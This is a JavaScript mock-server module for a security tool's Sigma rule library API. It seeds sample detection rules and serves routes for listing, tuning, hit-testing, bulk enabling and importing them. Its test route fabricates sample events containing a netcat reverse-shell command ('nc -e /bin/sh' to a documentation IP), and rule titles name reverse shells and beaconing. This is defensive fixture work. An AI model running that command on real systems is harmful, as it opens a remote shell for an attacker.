// The Sigma library routes of docs/API.md ("Sigma library") for the mock server: a few
// imported rules in each state, tuning, a hit test, bulk switches and imports.
const day = 86400000;
const iso = (ms) => new Date(ms).toISOString();

function rule(id, title, status, level, logsource, tactics, techniques, state, extra = {}) {
  const defaultEnabled = state === 'ok' && ['stable', 'test'].includes(status) && ['medium', 'high', 'critical'].includes(level);
  return {
    id, rule_id: `sigma-${id}`, title, status, level, severity: level === 'informational' ? 'info' : level, logsource, tactics, techniques,
    author: 'SigmaHQ contributors', enabled: defaultEnabled, default_enabled: defaultEnabled, state, tuned: false,
    description: `Detects ${title.toLowerCase()}.`, references: ['https://github.com/SigmaHQ/sigma'], tags: tactics.map((t) => `attack.${t}`),
    falsepositives: ['Administrative activity'], license: 'DRL-1.1', attribution: `Sigma rule ${id} by SigmaHQ contributors. License: Detection Rule License (DRL) 1.1.`,
    date: '2023-01-01', modified: '', imported: '2026-11-15T20:22:09Z', updated: '2026-12-13T20:22:09Z', path: `rules/${logsource.replace(/\//g, '_')}/${id}.yml`,
    yaml: `title: ${title}\nid: ${id}\nstatus: ${status}\nlevel: ${level}\nlogsource:\n  product: ${logsource.split('/')[0]}\n  category: ${logsource.split('/')[1] || ''}\ndetection:\n  selection:\n    CommandLine|contains: x\n  condition: selection\n`,
    compiled: state === 'unsupported' ? null : `id: sigma-${id}\ntitle: ${title}\nseverity: ${level}\ndetection:\n  __logsource:\n    kind: edr.process\n  selection:\n    process.command_line|contains: x\n  condition: __logsource and (selection)\n`,
    mapped_to: state === 'ok' ? logsource : null, kinds: state === 'ok' ? ['edr.process'] : [],
    problems: state === 'unsupported' ? ['the `fieldref` modifier (compare two fields) is not supported'] : [],
    unmapped: state === 'unmapped' ? [`logsource ${logsource}`] : [],
    tuning: { enabled: null, severity: null, exclusions: [] },
    hits_24h: 0,
    ...extra,
  };
}

export function sigmaState(now) {
  const rules = [
    rule('7f734ed0-4f47-46c0-837f-6ee62505abd9', 'Potential Netcat Reverse Shell Execution', 'test', 'high', 'linux/process_creation', ['execution'], ['T1059'], 'ok', { hits_24h: 3 }),
    rule('ba592c6d-6888-43c3-b8c6-689b8fe47337', 'Linux Base64 Encoded Pipe to Shell', 'test', 'medium', 'linux/process_creation', ['stealth'], ['T1140'], 'ok'),
    rule('bed26dea-4525-47f4-b24a-76e30e44ffb0', 'Audit Rules Deleted Via Auditctl', 'experimental', 'high', 'linux/process_creation', ['defense-impairment'], ['T1685.004'], 'ok'),
    rule('2975af79-28c4-4d2f-a951-9095f229df29', 'Cobalt Strike DNS Beaconing', 'test', 'critical', 'dns', ['command-and-control'], ['T1071.004'], 'ok'),
    rule('79a87aa6-e4bd-42fc-a5bb-5e6fbdcd62f5', 'Msiexec Quiet Installation', 'test', 'medium', 'windows/process_creation', ['stealth'], ['T1218.007'], 'unmapped'),
    rule('f01d1f70-cd41-42ec-9c0b-26dd9c22bf29', 'Process Deletion of Its Own Executable', 'test', 'medium', 'windows/file_delete', ['stealth'], ['T1070'], 'unsupported'),
  ];
  const report = (id, ago, source, author) => ({
    id, time: iso(now - ago), source, author, files: 3302, rules: 3302, added: id === 1 ? 3302 : 4, updated: id === 1 ? 0 : 37, unchanged: id === 1 ? 0 : 3261,
    compiled: 3299, mapped: 306, enabled_by_default: 266, enabled: 266, failed: [], duplicates: [],
    unsupported: [{ id: 'f01d1f70-cd41-42ec-9c0b-26dd9c22bf29', title: 'Process Deletion of Its Own Executable', problems: ['the `fieldref` modifier (compare two fields) is not supported'] }],
    unmapped_logsources: [{ name: 'windows/process_creation', count: 1296 }, { name: 'windows/registry_set', count: 208 }],
    unmapped_fields: [{ name: 'linux/process_creation ParentCommandLine', count: 7 }],
  });
  return {
    rules,
    imports: [report(2, 2 * day, 'sigma_all_rules.zip', 'inbox'), report(1, 30 * day, 'sigma_all_rules.zip', 'admin')],
    mapping: {
      inbox: '/srv/airgap-secops/sigma/inbox', mapping_file: null,
      logsources: [
        { name: 'linux process creation', product: 'linux', category: 'process_creation', service: null, kinds: ['edr.process'], fields: { Image: 'process.executable', CommandLine: 'process.command_line' } },
        { name: 'dns', product: null, category: 'dns', service: null, kinds: ['ndr.dns', 'zeek.dns', 'suricata.dns'], fields: { query: 'dns.question.name' } },
        { name: 'linux sshd', product: 'linux', category: null, service: 'sshd', kinds: ['sshd'], fields: {} },
      ],
    },
  };
}

const enabledOf = (r) => (r.state === 'unsupported' ? false : (r.tuning.enabled ?? r.default_enabled));
const LEVELS = ['critical', 'high', 'medium', 'low', 'info'];

function refresh(r) {
  r.enabled = enabledOf(r);
  r.severity = r.tuning.severity || (r.level === 'informational' ? 'info' : r.level);
  r.tuned = r.tuning.enabled !== null || r.tuning.severity !== null || r.tuning.exclusions.length > 0;
}

function filtered(S, f) {
  const q = String(f.q || '').toLowerCase();
  return S.rules.filter((r) => (!q || [r.title, r.id, r.author, ...r.tags, ...r.techniques].join(' ').toLowerCase().includes(q))
    && (!f.status || r.status === f.status) && (!f.level || r.level === f.level) && (!f.tactic || r.tactics.includes(f.tactic))
    && (!f.logsource || r.logsource === f.logsource) && (!f.state || r.state === f.state) && (!f.enabled || String(r.enabled) === f.enabled));
}

function stats(S) {
  return {
    total: S.rules.length, compiled: S.rules.filter((r) => r.state !== 'unsupported').length, mapped: S.rules.filter((r) => r.state === 'ok').length,
    default_enabled: S.rules.filter((r) => r.default_enabled).length, enabled: S.rules.filter((r) => r.enabled).length, tuned: S.rules.filter((r) => r.tuned).length,
  };
}

const SUMMARY = ['id', 'rule_id', 'title', 'status', 'level', 'severity', 'logsource', 'tactics', 'techniques', 'author', 'enabled', 'default_enabled', 'state', 'tuned', 'hits_24h'];
const pick = (r, keys) => Object.fromEntries(keys.map((k) => [k, r[k]]));
const detail = (r) => { const { hits_24h, ...d } = r; return d; };

function checkTuning(t) {
  if (t.severity != null && !LEVELS.includes(t.severity)) return 'severity is info, low, medium, high, critical or null';
  for (const e of t.exclusions || []) if (!e || !e.field || !['equals', 'contains'].includes(e.op) || !e.value) return 'exclusions are [{field, op: equals|contains, value}]';
  return null;
}

// Returns false when the path is not a Sigma route.
export function sigmaRoutes({ st, p, method, Q, body, raw, send, admin, analyst, audit }) {
  if (!p.startsWith('/api/sigma/')) return false;
  const S = (st.sigma ||= sigmaState(st.now));
  let m;
  if (p === '/api/sigma/rules' && method === 'GET') {
    const all = filtered(S, Q);
    const off = Number(Q.offset) || 0;
    const lim = Math.min(Math.max(Number(Q.limit) || 100, 1), 1000);
    const facets = {};
    for (const r of filtered(S, {})) {
      const bump = (k, v) => { (facets[k] ||= {})[v] = ((facets[k] || {})[v] || 0) + 1; };
      bump('status', r.status); bump('level', r.level); bump('logsource', r.logsource); bump('state', r.state); bump('enabled', String(r.enabled));
      for (const t of r.tactics) bump('tactic', t);
    }
    return send(200, { total: all.length, offset: off, rules: all.slice(off, off + lim).map((r) => pick(r, SUMMARY)), facets, stats: stats(S) });
  }
  if ((m = /^\/api\/sigma\/rules\/([^/]+)\/test$/.exec(p)) && method === 'POST') {
    if (analyst()) return true;
    const r = S.rules.find((x) => x.id === decodeURIComponent(m[1]));
    if (!r) return send(404, { error: 'Sigma rule not found' });
    if (r.state === 'unsupported') return send(400, { error: r.problems[0] });
    const days = body.days ?? 7;
    if (!(days >= 1 && days <= 30)) return send(400, { error: 'days is 1 to 30' });
    const excl = (body.tuning && body.tuning.exclusions) || r.tuning.exclusions;
    const hosts = ['web1', 'web2', 'db1'].filter((h) => !excl.some((e) => e.field === 'host' && (e.op === 'equals' ? e.value === h : h.includes(e.value))));
    const by_day = Array.from({ length: Math.min(days, 3) }, (_, i) => ({ day: iso(st.now - (2 - i) * day).slice(0, 10), hits: hosts.length ? i + 1 : 0 })).filter((d) => d.hits);
    const sample = hosts.map((h, i) => ({ id: `0190a000-0000-7000-8000-00000000${String(5100 + i)}`, time: iso(st.now - i * 3600000), host: h, kind: 'edr.process', message: `process started: nc -e /bin/sh 203.0.113.9 ${4444 + i}` }));
    return send(200, { hits: by_day.reduce((a, d) => a + d.hits, 0), scanned: 1240 * days, by_day, sample, days, truncated: false });
  }
  if ((m = /^\/api\/sigma\/rules\/([^/]+)$/.exec(p))) {
    const r = S.rules.find((x) => x.id === decodeURIComponent(m[1]));
    if (!r) return send(404, { error: 'Sigma rule not found' });
    if (method === 'GET') return send(200, detail(r));
    if (method === 'PATCH') {
      if (admin()) return true;
      const t = { ...r.tuning };
      for (const [k, v] of Object.entries(body)) {
        if (!['enabled', 'severity', 'exclusions'].includes(k)) return send(400, { error: `unknown key \`${k}\`` });
        t[k] = v;
      }
      t.exclusions ||= [];
      const bad = checkTuning(t);
      if (bad) return send(400, { error: bad });
      if (t.enabled === true && r.state === 'unsupported') return send(400, { error: `${r.problems[0]}; it cannot be enabled` });
      r.tuning = t;
      refresh(r);
      audit('sigma.tune', r.id, `enabled=${t.enabled ?? 'default'} severity=${t.severity ?? 'level'} exclusions=${t.exclusions.length}`);
      return send(200, detail(r));
    }
  }
  if (p === '/api/sigma/bulk' && method === 'POST') {
    if (admin()) return true;
    const ids = body.ids || (body.filter ? filtered(S, body.filter).map((r) => r.id) : null);
    if (!ids) return send(400, { error: 'give ids or a filter' });
    let changed = 0;
    for (const r of S.rules.filter((x) => ids.includes(x.id) && x.state !== 'unsupported')) {
      if (r.tuning.enabled !== (body.enabled ?? null)) { r.tuning = { ...r.tuning, enabled: body.enabled ?? null }; refresh(r); changed += 1; }
    }
    audit('sigma.bulk', body.enabled === true ? 'on' : body.enabled === false ? 'off' : 'default', `${changed} rules`);
    return send(200, { changed, stats: stats(S) });
  }
  if (p === '/api/sigma/import' && method === 'POST') {
    if (admin()) return true;
    const text = raw.toString();
    const name = (/filename="([^"]+)"/.exec(text) || [])[1];
    if (!name) return send(400, { error: 'the form needs a file' });
    if (!/\.(zip|tar\.gz|tgz|tar|ya?ml)$/i.test(name)) return send(400, { error: `${name}: not a zip, tar.gz or YAML file` });
    const r = { ...S.imports[0], id: S.imports[0].id + 1, time: iso(Date.now()), source: name, author: 'admin', added: 0, updated: 2, unchanged: S.imports[0].rules - 2 };
    S.imports.unshift(r);
    audit('sigma.import', name, `${r.rules} rules: ${r.added} added, ${r.updated} updated, ${r.enabled} enabled`);
    return send(200, r);
  }
  if (p === '/api/sigma/imports' && method === 'GET') return send(200, S.imports.slice(0, Math.min(Math.max(Number(Q.limit) || 10, 1), 100)));
  if (p === '/api/sigma/mapping' && method === 'GET') return send(200, S.mapping);
  return send(404, { error: `No route for ${method} ${p}.` });
}
